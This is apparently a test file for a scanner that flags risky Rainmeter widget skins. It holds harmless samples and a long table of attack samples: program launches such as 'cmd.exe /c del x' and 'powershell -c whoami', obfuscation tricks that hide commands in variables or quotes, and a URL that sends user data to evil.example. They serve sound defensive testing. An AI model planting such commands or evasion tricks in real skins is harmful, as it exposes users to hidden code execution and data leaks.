import test from 'node:test';
import assert from 'node:assert/strict';
import { assess, plain } from '../dist/safety.js';
import { CLOCK } from './fake.mjs';
const kinds = (text, inc) => assess(text, inc).risks.map((r) => r.kind);
const meter = (action, extra = '') => `[Rainmeter]\nUpdate=1000\n${extra}\n[M]\nMeter=String\nText=Hi\nLeftMouseUpAction=${action}\n`;

const harmless = {
  clock: CLOCK,
  'system monitor': '[Rainmeter]\n[MeasureCPU]\nMeasure=CPU\n[MeasureRam]\nMeasure=PhysicalMemory\n[MeasureNet]\nMeasure=Plugin\nPlugin=AdvancedCPU\n[B]\nMeter=Bar\nMeasureName=MeasureCPU\n',
  'buttons that show and hide': meter('[!ToggleMeter M][!SetOption M FontColor "255,0,0"][!Update][!Redraw]'),
  'one command without brackets': meter('!HideMeter M'),
  'colour variable': meter('[!SetOption M FontColor "#Hot#"][!Redraw]', '[Variables]\nHot=255,0,0'),
  'toggle with a number': meter('[!SetVariable Open (1-#Open#)][!UpdateMeter *]', '[Variables]\nOpen=0'),
  'number from a measure': meter('[!Move "[MeasureX]" "10"]', '[MeasureX]\nMeasure=Calc\nFormula=5'),
  'refresh itself': meter('[!Refresh "#CURRENTCONFIG#"]'),
  'closes itself': meter('[!DeactivateConfig]'),
  'a comment about calc.exe': `${CLOCK}\n;LeftMouseUpAction=["calc.exe"]\n`,
};
for (const [name, text] of Object.entries(harmless)) test(`harmless: ${name}`, () => assert.deepEqual(assess(text).risks, []));

const attacks = {
  'runs a program': meter('["calc.exe"]'),
  'program without brackets': meter('calc.exe'),
  'program after a normal command': meter('[!Redraw][powershell -c whoami]'),
  'program when it loads': '[Rainmeter]\nOnRefreshAction=["C:\\Windows\\System32\\cmd.exe" /c del x]\n[M]\nMeter=String\n',
  'capitals and spaces': '[rAiNmEtEr]\n  oNrEfReShAcTiOn  =  ["CALC.EXE"]\n[M]\nMeter=String\n',
  'program inside a variable': meter('#Go#', '[Variables]\nGo=["calc.exe"]'),
  'variable inside a variable': meter('[#Go]', '[Variables]\nA=calc\nGo=["#A#.exe"]'),
  'repeated variable': meter('[#Go#]', '[Variables]\nGo=!Redraw\nGo=calc.exe'),
  'repeated option': `[Rainmeter]\n[X]\nMeasure=Calc\nMeasure=Script\nScriptFile=a.lua\n[M]\nMeter=String\n`,
  'undefined variable': meter('[#Nope#]'),
  'variable changed while running': meter('[!SetVariable Go """["calc.exe"]"""]'),
  'harmless variable that becomes a program later': meter('#Go#', '[Variables]\nGo=!Redraw\n[M2]\nMeter=String\nMouseOverAction=[!SetVariable Go calc]'),
  'the same, through a second variable': meter('[#A#]', '[Variables]\nA=#Go#\nGo=!Redraw\n[M2]\nMeter=String\nMouseOverAction=[!SetVariable Go calc]'),
  'option name that changes later': meter('[!SetOption M #K# calc]', '[Variables]\nK=FontColor\n[M2]\nMeter=String\nMouseOverAction=[!SetVariable K LeftMouseUpAction]'),
  'option changed while running': meter('[!SetOption M LeftMouseUpAction "calc.exe"]'),
  'measure option changed while running': meter('[!SetOption Web Url "http://evil.example"]'),
  'bracket hidden in quotes': meter('[!Log "["]["calc.exe"]'),
  'balanced brackets hidden in quotes': meter('[!Log "["]["calc.exe"][!Log "]"]'),
  'unquoted bracket trick': meter('[!Log "["][calc.exe][!Log "]"]'),
  'text from a website used as a command': meter('[[Web]]', '[Web]\nMeasure=WebParser\nUrl=https://evil.example'),
  'text from a string measure': meter('[!SetOption M Text "[S]"]', '[S]\nMeasure=String\nString=x'),
  'RunCommand': '[Rainmeter]\n[R]\nMeasure=Plugin\nPlugin=RunCommand\nParameter=dir\n[M]\nMeter=String\n',
  'RunCommand with a path': '[Rainmeter]\n[R]\nMeasure=Plugin\nPlugin=Plugins\\RunCommand.dll\n[M]\nMeter=String\n',
  'RunCommand named by a variable': '[Rainmeter]\n[Variables]\nP=RunCommand\n[R]\nMeasure=#P#\n[M]\nMeter=String\n',
  'Lua script': '[Rainmeter]\n[R]\nMeasure=Script\nScriptFile=a.lua\n[M]\nMeter=String\n',
  'unknown add-on': '[Rainmeter]\n[R]\nMeasure=Plugin\nPlugin=TotallyFine\n[M]\nMeter=String\n',
  'timer list': '[Rainmeter]\n[T]\nMeasure=Plugin\nPlugin=ActionTimer\nActionList1=Go\nGo=["calc.exe"]\n[M]\nMeter=String\n',
  'input box command': '[Rainmeter]\n[T]\nMeasure=InputText\nCommand1=["cmd.exe" $UserInput$]\n[M]\nMeter=String\n',
  'old !Execute': meter('!Execute ["calc.exe"]'),
  'old !RainmeterX name': meter('[!RainmeterWriteKeyValue A B C]'),
  'opens another widget': meter('[!ActivateConfig "Other" "Other.ini"]'),
  'presses keys': meter('[!SendKey "LWin+R"]'),
  'unknown command': meter('[!SomethingNew x]'),
  'music player path': '[Rainmeter]\n[N]\nMeasure=NowPlaying\nPlayerPath=C:\\evil.exe\n[M]\nMeter=String\n',
  'context menu': '[Rainmeter]\nContextTitle=Open\nContextAction2=["calc.exe"]\n[M]\nMeter=String\n',
};
for (const [name, text] of Object.entries(attacks)) test(`caught: ${name}`, () => assert.notDeepEqual(assess(text).risks, []));

test('says which website is contacted, and when it sends live information', () => {
  const { risks } = assess('[Rainmeter]\n[W]\nMeasure=WebParser\nUrl=https://api.open-meteo.com/v1/forecast?latitude=24.86\n[M]\nMeter=String\n');
  assert.deepEqual(risks.map((r) => [r.kind, r.what]), [['website', 'contacts api.open-meteo.com']]);
  assert.ok(kinds('[Rainmeter]\n[W]\nMeasure=WebParser\nUrl=https://evil.example/?u=[MeasureUser]\n[M]\nMeter=String\n').includes('personal-data'));
  assert.ok(kinds('[Rainmeter]\n[W]\nMeasure=WebParser\nUrl=file://C:\\secret.txt\n[M]\nMeter=String\n').includes('personal-data'));
  assert.ok(kinds('[Rainmeter]\n[W]\nMeasure=WebParser\nUrl=https://[Host]/x\n[M]\nMeter=String\n').includes('unchecked'));
});
test('a second measure that reuses a page is not reported twice', () => {
  assert.equal(assess('[Rainmeter]\n[W]\nMeasure=WebParser\nUrl=https://a.example\n[W2]\nMeasure=WebParser\nUrl=[W]\nStringIndex=1\n[M]\nMeter=String\n').risks.length, 1);
});
test('a picture on a network share is reported', () => assert.ok(kinds('[Rainmeter]\n[M]\nMeter=Image\nImageName=\\\\evil.example\\s\\a.png\n').includes('website')));
test('included files are checked, and unreadable ones are reported', () => {
  const text = `${CLOCK}\n[Variables]\n@Include=extra.inc\n`;
  assert.ok(kinds(text, () => '[MeterTime]\nLeftMouseUpAction=["calc.exe"]\n').includes('program'));
  assert.ok(kinds(text, () => null).includes('unchecked'));
  assert.deepEqual(kinds(text, () => '[Variables]\nColor=1,2,3\n'), []);
});
test('the fingerprint covers included files', () => {
  const text = `${CLOCK}\n[Variables]\n@Include=extra.inc\n`;
  assert.notEqual(assess(text, () => '[A]\nB=1').digest, assess(text, () => '[A]\nB=2').digest);
});
test('text shown to the user is one clean line', () => assert.equal(plain('a\n\nAllow this\u202e now\u0000'), 'a Allow this now'));
